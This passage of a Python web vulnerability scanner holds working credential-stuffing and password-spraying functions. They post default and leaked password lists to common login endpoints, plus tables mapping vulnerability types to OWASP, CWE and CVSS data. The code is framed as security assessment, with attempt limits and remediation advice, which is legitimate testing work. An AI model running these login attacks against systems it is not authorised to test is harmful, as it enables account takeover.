    """Credential stuffing simulation using common leaked credentials."""
    section("CREDENTIAL STUFFING SIMULATION","🔑")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"

    # Common leaked credential pairs (top breached passwords)
    default_creds = [
        ("admin","admin"),("admin","password"),("admin","admin123"),
        ("admin","123456"),("admin","12345678"),("admin","password123"),
        ("admin","letmein"),("admin","welcome"),("admin","monkey"),
        ("admin","dragon"),("admin","master"),("admin","shadow"),
        ("root","root"),("root","toor"),("root","password"),
        ("user","user"),("user","password"),("user","12345"),
        ("test","test"),("guest","guest"),("admin","qwerty"),
        ("administrator","administrator"),("admin","changeme"),
        ("admin","1qaz2wsx"),("admin","iloveyou"),("admin","trustno1"),
    ]

    if wordlist and os.path.isfile(wordlist):
        try:
            with open(wordlist) as f:
                for line in f:
                    parts = line.strip().split(":")
                    if len(parts) == 2:
                        default_creds.append((parts[0],parts[1]))
        except Exception:
            pass

    login_paths = ["/login","/admin/login","/api/login","/auth",
                   "/wp-login.php","/signin","/user/login","/account/login"]

    success_signs = ["dashboard","logout","welcome","account","profile",
                     "token","access_token","authenticated","success"]
    fail_signs    = ["invalid","incorrect","failed","wrong","error",
                     "try again","please check"]

    found_logins = []
    for path in login_paths:
        ep = base + path
        try:
            r0 = SESSION.get(ep, timeout=TIMEOUT, verify=False)
            if r0.status_code not in (200, 302, 405): continue
        except Exception:
            continue

        info(f"  Stuffing: testing {ep} ({len(default_creds)} credential pairs)...")
        for user, passwd in default_creds[:25]:  # Limit to avoid DoS
            try:
                # Check for rate limiting first
                r = SESSION.post(ep, data={"username":user,"password":passwd,
                                           "user":user,"pass":passwd,
                                           "email":user,"login":user},
                                 timeout=TIMEOUT, verify=False)
                if r.status_code == 429:
                    info(f"  Stuffing: rate limited at {ep} (good — rate limit works)")
                    break
                resp_l = r.text.lower()
                if any(s in resp_l for s in success_signs) and not any(s in resp_l for s in fail_signs):
                    found_logins.append((ep, user, passwd))
                    add("credential_stuff", {
                        "type": "Default/Leaked Credentials Work",
                        "severity": "Critical",
                        "url": ep,
                        "username": user,
                        "password": passwd,
                        "detail": f"Login at {ep} accepted credential pair {user}:{passwd} — default or leaked password!",
                        "remediation": (
                            "1. Change all default passwords immediately\n"
                            "2. Implement multi-factor authentication\n"
                            "3. Enable account lockout after N failed attempts\n"
                            "4. Use HIBP API to check new passwords against breach database\n"
                            "5. Implement CAPTCHA on login form"),
                    })
                    vuln(f"Default Credentials: {user}:{passwd} at {ep}", "Critical")
            except Exception:
                pass
        if found_logins:
            break  # Stop after first success

    if not found_logins:
        good("Credential Stuffing: No default credentials accepted")


# ═══ PASSWORD SPRAYING SIMULATION (v15.0) ══════════════════════════
def password_spray_sim(url):
    """Password spraying simulation: common passwords × discovered usernames."""
    section("PASSWORD SPRAYING SIMULATION","💦")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"

    # Common spray passwords (1 per account to avoid lockout)
    spray_passwords = [
        "Password1!","Welcome1!","Summer2024!","Winter2024!",
        "Company1!","Hello123!","Qwerty123!","January2024!",
        "Spring2024!","Admin2024!","User2024!","Test1234!",
    ]

    # Discovered usernames from other modules
    discovered_users = set()
    # From user enumeration in other modules
    for cat in ["authn_bypass","login_brute","info_disclosure"]:
        for item in FINDINGS.get(cat,[]):
            if isinstance(item,dict) and "username" in item:
                discovered_users.add(item["username"])
    # Common usernames
    discovered_users.update(["admin","administrator","root","user","test","guest","support","info"])

    login_paths = ["/login","/api/login","/wp-login.php","/admin/login"]

    for path in login_paths:
        ep = base + path
        try:
            r0 = SESSION.get(ep, timeout=TIMEOUT, verify=False)
            if r0.status_code not in (200, 302, 405): continue
        except Exception:
            continue

        success_signs = ["dashboard","logout","token","welcome","account"]
        info(f"  Spray: testing {ep} ({len(discovered_users)} users × 1 password)...")

        for passwd in spray_passwords[:3]:  # Only 3 passwords to avoid lockout
            for user in list(discovered_users)[:10]:
                try:
                    r = SESSION.post(ep,
                                     data={"username":user,"password":passwd,"email":user},
                                     timeout=TIMEOUT, verify=False)
                    if r.status_code == 429:
                        info(f"  Spray: rate limited at {ep}")
                        return
                    if any(s in r.text.lower() for s in success_signs):
                        add("password_spray", {
                            "type": "Password Spraying Success",
                            "severity": "Critical",
                            "url": ep,
                            "username": user,
                            "password": passwd,
                            "detail": f"Password spraying: {user}:{passwd} succeeded at {ep}",
                            "remediation": "Enable MFA. Use account lockout. Monitor failed login patterns.",
                        })
                        vuln(f"Password Spraying: {user}:{passwd} at {ep}", "Critical")
                        return
                except Exception:
                    pass
        break  # Only test first login endpoint

    good("Password Spraying: No successful spray attack")



# ═══════════════════════════════════════════════════════════════════
# v15.0 — CAT_META ADDITIONS
# ═══════════════════════════════════════════════════════════════════
_V15_CAT_META = {
    "http_smuggling": {
        "owasp": "A03:2021 — Injection",
        "cwe": "CWE-444 (Inconsistent Interpretation of HTTP Requests)",
        "cvss": 9.0,
        "biz": "Cache poisoning, ACL bypass, hijacking other users' requests",
    },
    "cache_poison": {
        "owasp": "A05:2021 — Security Misconfiguration",
        "cwe": "CWE-693 (Protection Mechanism Failure)",
        "cvss": 8.1,
        "biz": "Mass XSS, credential theft, defacement at CDN scale",
    },
    "websocket": {
        "owasp": "A01:2021 — Broken Access Control",
        "cwe": "CWE-346 (Origin Validation Error)",
        "cvss": 8.0,
        "biz": "Real-time data theft, impersonation, chat hijacking",
    },
    "race_condition": {
        "owasp": "A04:2021 — Insecure Design",
        "cwe": "CWE-362 (Race Condition)",
        "cvss": 8.1,
        "biz": "Free purchases, duplicate coupon redemption, financial fraud",
    },
    "mass_assign": {
        "owasp": "A03:2021 — Injection",
        "cwe": "CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)",
        "cvss": 8.8,
        "biz": "Privilege escalation, account takeover, data integrity breach",
    },
    "hpp": {
        "owasp": "A03:2021 — Injection",
        "cwe": "CWE-235 (Improper Handling of Extra Parameters)",
        "cvss": 5.3,
        "biz": "Filter bypass, logic manipulation, WAF evasion",
    },
    "oauth_oidc": {
        "owasp": "A07:2021 — Identification and Authentication Failures",
        "cwe": "CWE-601 (URL Redirection to Untrusted Site)",
        "cvss": 9.8,
        "biz": "Account takeover, authorization code theft, impersonation",
    },
    "jwt_confusion": {
        "owasp": "A02:2021 — Cryptographic Failures",
        "cwe": "CWE-347 (Improper Verification of Cryptographic Signature)",
        "cvss": 9.8,
        "biz": "Full account takeover, privilege escalation, session forgery",
    },
    "sub_takeover": {
        "owasp": "A05:2021 — Security Misconfiguration",
        "cwe": "CWE-350 (Reliance on Reverse DNS Resolution for a Security-Critical Action)",
        "cvss": 8.1,
        "biz": "Phishing via trusted domain, malware distribution, XSS",
    },
    "email_inject": {
        "owasp": "A03:2021 — Injection",
        "cwe": "CWE-93 (Improper Neutralization of CRLF Sequences)",
        "cvss": 5.3,
        "biz": "Spam relay, phishing via trusted domain, reputation damage",
    },
    "cloud_storage": {
        "owasp": "A05:2021 — Security Misconfiguration",
        "cwe": "CWE-732 (Incorrect Permission Assignment for Critical Resource)",
        "cvss": 9.8,
        "biz": "Mass data breach, PII exposure, regulatory fines, ransomware staging",
    },
    "aws_imds": {
        "owasp": "A10:2021 — Server-Side Request Forgery",
        "cwe": "CWE-918 (Server-Side Request Forgery)",
        "cvss": 10.0,
        "biz": "Full AWS account takeover, cloud infrastructure compromise",
    },
    "cert_trans": {
        "owasp": "A05:2021 — Security Misconfiguration",
        "cwe": "CWE-200 (Exposure of Sensitive Information)",
        "cvss": 5.3,
        "biz": "Attack surface mapping, shadow IT discovery, targeted attacks",
    },
    "graphql_deep": {
        "owasp": "A03:2021 — Injection",
        "cwe": "CWE-285 (Improper Authorization)",
        "cvss": 8.5,
        "biz": "Schema enumeration, DoS amplification, data exfiltration",
    },
    "deserial_deep": {
        "owasp": "A08:2021 — Software and Data Integrity Failures",
        "cwe": "CWE-502 (Deserialization of Untrusted Data)",
        "cvss": 9.8,
        "biz": "Remote code execution, full server compromise",
    },
    "ssti_adv": {
        "owasp": "A03:2021 — Injection",
        "cwe": "CWE-94 (Code Injection)",
        "cvss": 9.8,
        "biz": "Remote code execution, data exfiltration, server compromise",
    },
    "dom_clobber": {
        "owasp": "A03:2021 — Injection",
        "cwe": "CWE-79 (Cross-Site Scripting)",
        "cvss": 6.1,
        "biz": "DOM manipulation, XSS via config override, session theft",
    },
    "redos": {
        "owasp": "A06:2021 — Vulnerable and Outdated Components",
        "cwe": "CWE-1333 (Inefficient Regular Expression Complexity)",
        "cvss": 7.5,
        "biz": "Application DoS with single request, service disruption",
    },
    "http2_attack": {
        "owasp": "A05:2021 — Security Misconfiguration",
        "cwe": "CWE-400 (Uncontrolled Resource Consumption)",
        "cvss": 7.5,
        "biz": "DDoS amplification, header injection, response splitting",
    },
    "passive_recon": {
        "owasp": "A05:2021 — Security Misconfiguration",
        "cwe": "CWE-200 (Exposure of Sensitive Information)",
        "cvss": 5.3,
        "biz": "Attack surface mapping, exposed infrastructure, targeted attacks",
    },
    "credential_stuff": {
        "owasp": "A07:2021 — Identification and Authentication Failures",
        "cwe": "CWE-307 (Improper Restriction of Excessive Authentication Attempts)",
        "cvss": 9.8,
        "biz": "Mass account takeover, data breach, financial fraud",
    },
    "password_spray": {
        "owasp": "A07:2021 — Identification and Authentication Failures",
        "cwe": "CWE-307 (Improper Restriction of Excessive Authentication Attempts)",
        "cvss": 9.8,
        "biz": "Account takeover, internal access, privilege escalation",
    },
}

CAT_META.update(_V15_CAT_META)

# ═══════════════════════════════════════════════════════════════════
# v15.0 — CAT_TITLES ADDITIONS
# ═══════════════════════════════════════════════════════════════════
_V15_CAT_TITLES = {
    "http_smuggling":  ("📦", "HTTP Request Smuggling"),
    "cache_poison":    ("🗑",  "Cache Poisoning"),
    "websocket":       ("🔌", "WebSocket Security"),
    "race_condition":  ("🏁", "Race Condition"),
    "mass_assign":     ("📋", "Mass Assignment"),
    "hpp":             ("🔀", "HTTP Parameter Pollution"),
    "oauth_oidc":      ("🔐", "OAuth/OIDC Misconfiguration"),
    "jwt_confusion":   ("🔑", "JWT Algorithm Confusion"),
    "sub_takeover":    ("🌐", "Subdomain Takeover"),
    "email_inject":    ("✉",  "Email Header Injection"),
    "cloud_storage":   ("☁",  "Cloud Storage Misconfiguration"),
    "aws_imds":        ("☁",  "AWS IMDS SSRF"),
    "cert_trans":      ("🔍", "Certificate Transparency Recon"),
    "graphql_deep":    ("⬡",  "GraphQL Deep Testing"),
    "deserial_deep":   ("⚙",  "Deserialization Detection"),
    "ssti_adv":        ("🧮", "Advanced Template Injection"),
    "dom_clobber":     ("🧱", "DOM Clobbering"),
    "redos":           ("🐢", "ReDoS — Regex DoS"),
    "http2_attack":    ("🚀", "HTTP/2 Attacks"),
    "passive_recon":   ("🔭", "Passive Recon"),
    "credential_stuff":("🔑", "Credential Stuffing"),
    "password_spray":  ("💦", "Password Spraying"),
}

CAT_TITLES.update(_V15_CAT_TITLES)

# ═══════════════════════════════════════════════════════════════════
# Entry point — must be LAST so all functions above are defined
# ═══════════════════════════════════════════════════════════════════
if __name__ == "__main__":
    main()
